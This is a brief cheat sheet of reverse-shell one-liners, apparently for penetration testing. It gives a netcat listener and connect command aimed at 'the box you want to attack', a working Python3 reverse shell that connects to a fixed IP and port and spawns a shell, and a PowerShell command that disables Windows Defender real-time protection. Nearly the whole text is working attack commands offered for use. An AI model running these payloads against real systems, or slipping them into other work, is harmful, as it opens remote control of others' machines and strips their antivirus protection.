Some basic reverse shells here. You can find a lot of these online with a simple search.

# Netcat

```nc -lvp 9825``` (set listener up on 10.0.17.86)

```nc 10.0.17.86 9825``` (on the box you want to attack, run this)

# Python3

```python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.86",9825));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("sh")'```

Creates a reverse shell using python


# Disabling Windows Defender with powershell


```Set-MpPreference -DisableRealtimeMonitoring $true```